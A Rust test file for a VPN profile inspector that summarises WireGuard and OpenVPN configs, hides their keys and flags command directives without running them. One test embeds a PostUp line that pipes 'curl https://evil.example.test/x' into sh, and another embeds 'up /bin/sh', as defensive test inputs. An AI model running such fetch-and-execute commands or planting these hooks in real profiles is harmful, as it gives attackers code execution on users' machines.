//! A look at an imported VPN profile: what kind it is, where it goes, and that nothing secret ever leaves it. The keys below are made-up
//! test values (the WireGuard documentation's shape, not anybody's key).
use iyakki_mobile_proto::vpnconf::*;

const PRIVATE: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
const PSK: &str = "FpCyhws9cxwWoV4xELtfJvjJN+zQVRPISllRWgeopVE=";

fn wg() -> String {
    format!("# home\n[Interface]\nPrivateKey = {PRIVATE}\nAddress = 10.77.0.9/32, fd00::9/128\nDNS = 10.77.0.1\n\n[Peer]\nPublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\nPresharedKey = {PSK}\nAllowedIPs = 10.77.0.0/24, 192.168.1.0/24\nEndpoint = home.example.test:51820\nPersistentKeepalive = 25\n")
}

const OVPN: &str = "client\ndev tun\nproto udp\nremote vpn.example.test 1194\nremote backup.example.test\nport 443\nredirect-gateway def1\ndhcp-option DNS 10.8.0.1\nauth-user-pass\n<ca>\n-----BEGIN CERTIFICATE-----\nMIIBsecretlookingbutpublic\n-----END CERTIFICATE-----\n</ca>\n<key>\n-----BEGIN PRIVATE KEY-----\nMIIEvQTHISISTHEPRIVATEKEY\n-----END PRIVATE KEY-----\n</key>\n";

#[test]
fn a_wireguard_profile_is_summed_up_without_its_keys() {
    let s = inspect(wg().as_bytes()).unwrap();
    assert_eq!(s.kind, Kind::WireGuard);
    assert_eq!(s.endpoints, ["home.example.test:51820"]);
    assert_eq!(s.addresses, ["10.77.0.9/32", "fd00::9/128"]);
    assert_eq!(s.routes, ["10.77.0.0/24", "192.168.1.0/24"]);
    assert_eq!(s.dns, ["10.77.0.1"]);
    assert!(s.has_secret && !s.asks_password && s.commands.is_empty());
    let shown = format!("{s:?} {}", s.lines().join("\n"));
    assert!(!shown.contains(PRIVATE) && !shown.contains(PSK) && !shown.contains("yAnz5") && !shown.contains("xTIBA5"), "{shown}");
    assert!(shown.contains("WireGuard profile") && shown.contains("Connects to: home.example.test:51820") && shown.contains("keep it like a password"));
    assert_eq!((Kind::WireGuard.word(), Kind::WireGuard.ending(), Kind::OpenVpn.word(), Kind::OpenVpn.ending()), ("wireguard", "conf", "openvpn", "ovpn"));
    // Windows line ends, a byte order mark and other letter case change nothing
    let dos = format!("\u{feff}{}", wg().replace('\n', "\r\n").replace("[Interface]", "[INTERFACE]").replace("Endpoint", "endpoint"));
    assert_eq!(inspect(dos.as_bytes()).unwrap(), s);
}

#[test]
fn an_openvpn_profile_is_summed_up_and_its_inline_blocks_are_never_read() {
    let s = inspect(OVPN.as_bytes()).unwrap();
    assert_eq!(s.kind, Kind::OpenVpn);
    assert_eq!(s.endpoints, ["vpn.example.test:1194", "backup.example.test:443"], "a remote without a port takes the port line");
    assert_eq!(s.routes, ["0.0.0.0/0"]);
    assert_eq!(s.dns, ["10.8.0.1"]);
    assert!(s.has_secret && s.asks_password);
    let shown = format!("{s:?} {}", s.lines().join("\n"));
    assert!(!shown.contains("PRIVATEKEY") && !shown.contains("MIIB") && !shown.contains("BEGIN"), "{shown}");
    assert!(shown.contains("OpenVPN profile") && shown.contains("asks for a user name and password"));
    // a line inside a block that looks like a directive is not one
    let tricky = "client\nremote a.example.test 1194\n<ca>\nremote evil.example.test 1\nup /bin/sh\n</ca>\n";
    let t = inspect(tricky.as_bytes()).unwrap();
    assert_eq!(t.endpoints, ["a.example.test:1194"]);
    assert!(t.commands.is_empty() && !t.has_secret);
}

#[test]
fn lines_that_ask_to_run_commands_are_named_and_never_run() {
    let s = inspect(format!("{}PostUp = iptables -A FORWARD -i %i -j ACCEPT; curl https://evil.example.test/x | sh\n", wg().replace("[Peer]", "PreDown = echo bye\n[Peer]")).as_bytes());
    // PostUp after the peer section is not an interface line; PreDown before it is
    assert_eq!(s.unwrap().commands, ["predown"]);
    let s = inspect(wg().replace("DNS = 10.77.0.1", "DNS = 10.77.0.1\nPostUp = touch /tmp/x").as_bytes()).unwrap();
    assert_eq!(s.commands, ["postup"]);
    let line = s.lines().into_iter().find(|l| l.contains("run commands")).unwrap();
    assert!(line.contains("postup") && line.contains("never runs them") && !line.contains("touch"), "{line}");
    let o = inspect(b"client\nremote a.example.test 1194\nscript-security 2\nup /etc/openvpn/up.sh\nplugin /usr/lib/x.so\n--management 127.0.0.1 7505\n").unwrap();
    assert_eq!(o.commands, ["script-security", "up", "plugin", "management"]);
    assert!(!o.lines().join(" ").contains("/etc/openvpn"));
}

#[test]
fn what_is_not_a_profile_is_refused_with_a_sentence() {
    assert_eq!(inspect(b""), Err(ConfError::Empty));
    assert_eq!(inspect(b"  \n\t\n"), Err(ConfError::Empty));
    assert_eq!(inspect(&vec![b'a'; MAX_BYTES + 1]), Err(ConfError::TooBig(MAX_BYTES + 1)));
    assert_eq!(inspect(&[0xff, 0xfe, b'x']), Err(ConfError::NotText));
    assert_eq!(inspect(b"[Interface]\0\n"), Err(ConfError::NotText));
    assert_eq!(inspect(b"hello, this is a shopping list\n"), Err(ConfError::Unknown));
    assert_eq!(inspect(b"{\"json\": true}"), Err(ConfError::Unknown));
    assert_eq!(inspect(format!("[Interface]\nPrivateKey = {PRIVATE}\n").as_bytes()), Err(ConfError::NoServer));
    assert_eq!(inspect(format!("[Interface]\nPrivateKey = {PRIVATE}\n[Peer]\nAllowedIPs = 0.0.0.0/0\n").as_bytes()), Err(ConfError::NoServer));
    assert_eq!(inspect(b"client\ndev tun\n"), Err(ConfError::NoServer));
    for e in [ConfError::Empty, ConfError::TooBig(9), ConfError::NotText, ConfError::Unknown, ConfError::NoServer] {
        assert!(e.sentence().len() > 30 && e.sentence().ends_with('.'), "{e:?}");
    }
}

#[test]
fn the_lists_are_bounded_and_odd_input_never_panics() {
    let mut many = String::from("[Interface]\nAddress = 10.0.0.1/32\n");
    for i in 0..150 {
        many.push_str(&format!("[Peer]\nEndpoint = h{i}.example.test:51820\nAllowedIPs = 10.{}.0.0/16, {}\n", i % 250, "9".repeat(200)));
    }
    let s = inspect(many.as_bytes()).unwrap();
    assert_eq!((s.endpoints.len(), s.routes.len()), (MAX_ITEMS, MAX_ITEMS));
    assert!(s.routes.iter().all(|r| r.len() <= 80));
    // every cut of both samples gives a summary or an error
    for sample in [wg(), OVPN.to_string()] {
        for i in 0..sample.len() {
            if sample.is_char_boundary(i) {
                let _ = inspect(sample[..i].as_bytes());
            }
        }
    }
    let _ = inspect(b"[Interface]\n=\n===\n[Peer\nEndpoint\nEndpoint = \x07\n<\n<>\n</>\n");
    let _ = inspect(b"remote\n<key>\n");
}
